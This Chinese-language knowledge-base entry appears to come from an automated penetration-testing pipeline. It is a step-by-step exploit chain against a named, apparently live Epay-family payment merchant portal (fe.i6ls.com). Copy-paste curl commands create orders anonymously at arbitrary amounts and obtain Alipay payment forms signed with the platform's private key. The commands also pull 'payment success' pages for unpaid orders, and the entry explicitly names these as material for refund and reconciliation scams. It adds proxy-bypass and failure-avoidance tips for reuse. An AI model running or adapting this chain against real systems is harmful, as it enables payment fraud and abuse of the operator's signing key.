# 秋风支付/Epay SPA 商户端：/user/testpay 匿名建单链（金额零校验 → 平台私钥现签 → /gold 伪支付成功页）

> 实例：`https://fe.i6ls.com`（秋风支付平台；Epay/彩虹易支付系，Vue3 SPA 商户端 + PHP 后端，腾讯 EdgeOne 前置）
> 来源：task#218 / finding_id=3151（verdict=verified）。零 Cookie、零口令、零真实支付。

## 0. 一句话与链路

五道关卡对匿名者全部开放，一条链走完：

| 环节 | 接口 | 需要什么身份 | 实测 |
|---|---|---|---|
| ① CSRF 钥匙 | `GET /user/testpay/init` | 无 | 200/280B，免费下发 32hex `csrf_token` |
| ② 订单写入 | `POST /user/testpay/submit` | 无（token 来自①） | 200/96B，返回真实 19 位 `trade_no` |
| ③ 金额定价 | 同上 `money` 参数 | — | 服务端仅判 `>0`：`1e9`→¥99999999.99，`0.001`→¥0.00 |
| ④ 支付签名 | `GET /payment/submit?typeid=1&trade_no=` | 无 | 平台真实商户私钥 RSA2 现签支付宝表单 |
| ⑤ 支付回执 | `GET /gold?out_trade_no=` | 无 | 未付款单也渲染「支付成功 + 应付金额」 |

能力边界（务必如实）：**拿到的是「匿名写订单 + 任意定价 + 平台代签 + 伪成功页」，不是服务器/数据库立足点，也不等于真实到账。** `/gold` 的「支付成功」是模板固定文案（页面 status/paid/isPay 关键字命中数为 0），必须用同单 `check_status` 复核，**不得据此宣称入账**。

## 1. 前置条件

1. 目标为 Epay/彩虹易支付系 **Vue3 SPA 商户端**：`GET /user/` 返回 `<div id="app"></div>` + `/static/assets/index-*.js`。老模板（`/user/login.php` + `/user/ajax.php?act=…`）不适用本条目路径。
2. 站长开启测试支付：`GET /user/testpay/init` 回 `{"code":200}`。回 401/404/HTML 兜底页则整链不可用，直接停手。
3. **零账号、零 Cookie、零口令、零签名**；`PHPSESSID` 可自造 32hex，服务端原样回写不换发（CSRF 门与登录门同时缺位）。
4. **通道铁律**：`curl -sk --noproxy '*'` 直连。本族目标走平台 mitm 代理会 CONNECT 502 / TLS EOF / 响应体被改写 → 全阴性假结论。
5. 桌面 Chrome UA；串行间隔 ≥3s（站点级限流）。预算：≤50 发/入口、≤5 分钟。
6. 本族失败恒为 `HTTP 200 + {"code":4xx}`，**不要用 HTTP 状态码判成败**。

## 2. 复现（可直接粘贴）

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
HDR=(-H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" -H "Origin: $H" -A "$UA")
```

### Step 1 · init：零凭据签发 token（主判据 A）

```bash
SID=$(openssl rand -hex 16)
curl -sk --noproxy '*' -b "PHPSESSID=$SID" "${HDR[@]}" "$H/user/testpay/init"
```

```http
GET /user/testpay/init HTTP/1.1
Host: <epay-spa-host>
X-Requested-With: XMLHttpRequest
Referer: https://<epay-spa-host>/user/
Origin: https://<epay-spa-host>
Cookie: PHPSESSID=<自造 32hex>
```

实测 `HTTP/1.1 200 OK / 280B`：

```json
{"code":200,"msg":"ok","data":{"csrf_token":"<32hex>","trade_no":"20261113013121126","money":1,
 "paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],"captcha_open":0,"sitename":"秋风支付平台"}}
```

三个要点：`captcha_open=0`（验证码组件在线但未被 testpay 强制）；csrf 免费下发；`Set-Cookie` 把自造 PHPSESSID 原样回写。

> 注意：init 返回的 19 位 `trade_no` **不入库**——读回该单号 `/gold` 显「订单号不存在」。真实建单发生在 submit。

### Step 2 · submit：匿名建单（主判据 B）

```bash
curl -sk --noproxy '*' -b "PHPSESSID=$SID" "${HDR[@]}" \
  --data "money=0.01&typeid=1&csrf_token=<32hex>" "$H/user/testpay/submit"
```

实测 `200 / 96B`：

```json
{"code":200,"msg":"ok","data":{"url":"/payment/submit?typeid=1&trade_no=2026111301312583784"}}
```

返回的 19 位单号与 init 占位号不同 ⇒ 真实写入订单表。
若回 `200/37B {"code":400,"msg":"CSRF TOKEN ERROR"}`：token 与会话/时效绑定，必须同一 cookie jar 内先 init 现取，别重放旧 token。
若回 `200/35B {"code":401,"msg":"login required"}`：该实例没有此缺口，停手。

### Step 3 · money 单变量差分：证明服务端只判 `>0`

```bash
for M in 0 -0.01 "0.01'" "money[]=0.01" 0.001 1000000 1000000000; do
  curl -sk --noproxy '*' -b "PHPSESSID=$SID" "${HDR[@]}" \
    --data "$( [[ $M == money* ]] && echo "$M" || echo "money=$M" )&typeid=1&csrf_token=<32hex>" \
    "$H/user/testpay/submit"; echo; sleep 3
done
```

| money 取值 | 响应 | 含义 |
|---|---|---|
| `0` | 400「金额不合法」 | 下界存在 |
| `-0.01` | 400「金额不合法」 | 符号判断 |
| `0.01'` | 400「金额不合法」 | 单引号未进 SQL，无报错、无注入 |
| `money[]=0.01` | 400「金额不合法」 | 数组型被拒 |
| `0.001` | 200 建单，读回 **¥0.00** | 无小数位校验，超长小数静默归零 |
| `1000000` | 200 建单，读回 **¥1000000.00** | 无商户单价约束 |
| `1000000000` | 200 建单，读回 **¥99999999.99** | 无上限；整数位截断到 8 位（疑似 decimal(10,2)） |

⇒ 服务端只做「数值 > 0」判断，无商户单价约束、无上下限、无整数位校验。

### Step 4 · /payment/submit：平台私钥为任意金额现签（决定性）

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=1&trade_no=<trade_no>"
```

实测 `200 / 3546B`，返回隐藏域 `alipaysubmit` 表单，`action='https://openapi.alipay.com/gateway.do?charset=UTF-8'`：

```html
app_id=2021004109694234
method=alipay.trade.page.pay   sign_type=RSA2   version=1.0   format=json
timestamp=2026-11-13 01:34:05
notify_url=https://fe.i6ls.com/pay/notify/<trade_no>/
return_url=https://fe.i6ls.com/pay/return/<trade_no>/
biz_content={"out_trade_no":"<trade_no>","total_amount":1000000,"subject":"支付测试",
 "time_expire":"2026-11-13 03:34:05","business_params":{"mc_create_trade_ip":"<client_ip>"},
 "product_code":"FAST_INSTANT_TRADE_PAY"}
sign=<344 字符 base64，RSA2048，平台私钥现签>
```

判读三点：
1. `biz_content.total_amount` **等于提交金额**（`1e9` 单为 `99999999.99`，`0.001` 单为 `0`）⇒ 签名内容随客户端定价走。
2. `sign` 为平台真实商户私钥现签，验证者零密钥 ⇒ 匿名者可直接把该表单 POST 到 `openapi.alipay.com` 发起真实收款单。
3. `app_id` 为平台真实商户号（公开标识，非密钥）；表单不含任何验证者可控的私钥材料。

### Step 5 · /gold 伪支付成功回执（关键增量）

```bash
curl -sk --noproxy '*' -A "$UA" "$H/gold?out_trade_no=<trade_no>"
sleep 2
curl -sk --noproxy '*' -A "$UA" "$H/payment/check_status?trade_no=<trade_no>"
sleep 2
curl -sk --noproxy '*' -A "$UA" "$H/paypage/success?trade_no=<trade_no>"
```

实测（同一未付款单）：

- `GET /gold?out_trade_no=<trade_no>` → `200 / 3010B`
  ```html
  <div class="text">¥99999999.99</div>
  <p>支付成功！请点击按钮返回商家页面</p>
  ... jumpOutUrl:'https://fe.i6ls.com/pay/return/<trade_no>/'
  ```
- `GET /payment/check_status?trade_no=<trade_no>` → `{"code":-1,"msg":"未付款"}`
- `GET /paypage/success?trade_no=<trade_no>` → 页面正文「订单未完成支付」

⇒ **`/gold` 只判「订单存在」，不判支付状态**，就把「支付成功 + 应付金额」渲染给任何人。可直接做对账诈骗 / 客服退款诈骗的截图素材，也能让下游自动化对账误判已付。
同时这也意味着：`/gold` 的「支付成功」**不能作为到账证据**，定性时必须与 `check_status` 对照。

### Step 6 · 阴性对照（缺一不可）

```bash
# ① 编造单号 → /gold 必须回「订单号不存在」而不是成功页
curl -sk --noproxy '*' -A "$UA" "$H/gold?out_trade_no=2026111301999999999"

# ② 注入变体（' / '' / AND '1'='1 / AND 1=1 / 1)）→ 全部「订单号不存在」且无 SQL 报错 ⇒ 参数化
# ③ 匿名面边界：/user/testpay/{index,config,notify,check,html,demo,test} → 200/35B {"code":404,"msg":"page not found"}
#    （仅 init / submit / success 三个 action 存在）
# ④ /user/ajax.php?act=testpay → 35B 404；/user/auth/checkLogin → {"code":200,"data":{"isLogin":false}}
# ⑤ typeid=0 → 「当前支付方式无法使用」(1841B)；typeid=2 → 1489B 跳转页（无商户参数外泄）
```

## 3. 判据矩阵

| 观测 | 含义 |
|---|---|
| init `200/280B` + `csrf_token` + `captcha_open=0` | 测试支付开启，匿名链可用 |
| submit `200/96B` + `data.url=/payment/submit?…trade_no=` | **匿名建单成功**（真单号） |
| submit `200/37B`「CSRF TOKEN ERROR」 | 已越过登录门，卡在 action 内 CSRF，需同会话现取 token |
| submit `200/35B`「login required」 | 该实例已修，停手 |
| money `0/-x` → 400、`0.001`/`1e9` → 200 | 只判 `>0`，定价不受控 |
| `/payment/submit` 返回 `sign_type=RSA2` + 344B sign + total_amount 与提交一致 | **平台私钥代签成立** |
| `/gold` 显示「支付成功」而 `check_status` 回「未付款」 | **伪成功回执成立**（非入账） |

## 4. 危害与能力边界

1. **匿名无限量写订单库**：每次 init+submit 成本为零，可批量污染商户流水（下拉库容量、干扰对账、制造客服工单噪音）。仍受站点限流约束，验证时只做点值抽样。
2. **金额由验证者任意指定并被平台私钥签名**：零密钥即可获得可直投 `openapi.alipay.com` 的合法下单请求（真实商户账户收款、钓鱼收款页、代付对账欺诈），平台承担签名密钥滥用与商户资质风险。
3. **伪支付成功回执页**：`/gold` 对未付款单无条件渲染成功文案 + 应付金额，可作对账/客服诈骗素材。
4. **金额精度缺陷叠加**：`0.001`→`¥0.00`、`1000000000`→`¥99999999.99`，订单表金额与调用方意图不一致，属可被利用的对账污染点。
5. **不构成**：后台会话、订单列表、服务器/数据库权限；未取得任何真实支付/到账。

## 5. 证伪条件

出现以下任一即推翻本条结论：
- money 超过商户单价时 submit 返回 400 或被改价；
- `/payment/submit` 的 `total_amount` 与提交金额不一致，或签名为空/固定；
- `/gold` 对未付款单显示「订单未完成支付」。

## 6. 常见失败原因

1. **走了代理/mitm** → CONNECT 502 / TLS EOF / 响应被改写，全读成阴性。必须 `--noproxy '*'`，必要时 `--resolve <host>:443:<origin_ip>`。
2. **打错架构**：老模板用 `/user/ajax.php?act=testpay`，SPA 分支下该路径 404；先 `GET /user/` 判 `<div id="app">`。
3. **测试支付未开**：init 非 200（如 401/404）时整链不可用。
4. **csrf 重放**：token 与会话/时效绑定，必须同一 cookie jar 先 init。
5. **拿 init 的 trade_no 当已建单**：init 单号只是占位，读 /gold 回「订单号不存在」。
6. **拿 HTTP 码判成败**：本族失败都是 200 + `{"code":4xx}`，401 与 404 还同为 35B，必须读 body。
7. **把 /gold 的「支付成功」当到账**：模板固定文案，必须用同单 `check_status` / `paypage/success` 复核。
8. **缺 X-Requested-With**：可能落 2020B 级自定义 HTML 兜底页，把存在性判断全带偏。

## 7. 与既有条目的关系

- **kb#28586**（同目标 task#218，`epay-spa-testpay-controller-auth-gap-success-order-oracle`）：解释「为什么零会话能走到这一步」——`/user/testpay` 控制器级登录门未覆盖 + success 三态 oracle。本条是它的下游利用链闭环。
- **kb#28505**（同目标 task#216，`epay-testpay-submit-money-unvalidated-order-amount`）：首次坐实 money 无校验；本条补齐亿元档截断、0.001 归零与 `/gold` 伪回执矛盾。
- **kb#28412**（`epay-route-mode-noext-gold-paypage-success-order-oracle`）：`/gold` 路由式三档 oracle + 身份无关性逐字节同一；本条补充「命中档成功文案与真实支付状态矛盾」这一危害定性。
- **kb#28127 / #28229 / #28152 / #27992**：`.php` 直连形态的 gold / paypage/success / cashier / wxtrans，与路由式形态互斥，先判形态。
- 建议复用顺序：kb#28586 定性鉴权缺口 → 本条跑通全链（金额 + 现签 + 伪回执）→ kb#28412 做订单读取面扩展。